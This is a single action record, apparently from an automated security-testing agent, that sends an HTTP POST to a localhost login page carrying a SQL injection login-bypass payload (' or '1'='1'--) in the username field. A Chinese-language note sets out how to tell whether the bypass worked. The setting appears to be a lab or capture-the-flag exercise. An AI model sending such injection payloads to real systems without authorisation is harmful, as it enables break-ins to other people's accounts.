# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 与基线对比；有Set-Cookie/跳转/内容差异即绕过成立","directly_call_identifier":"sqli_universal_password_2","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=' or '1'='1'--\u0026password=x","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32880/index.php"},"identifier":"sqli_payload2","next_movements":[{"id":"sqli_universal_p2","op":"doing"}]}
```

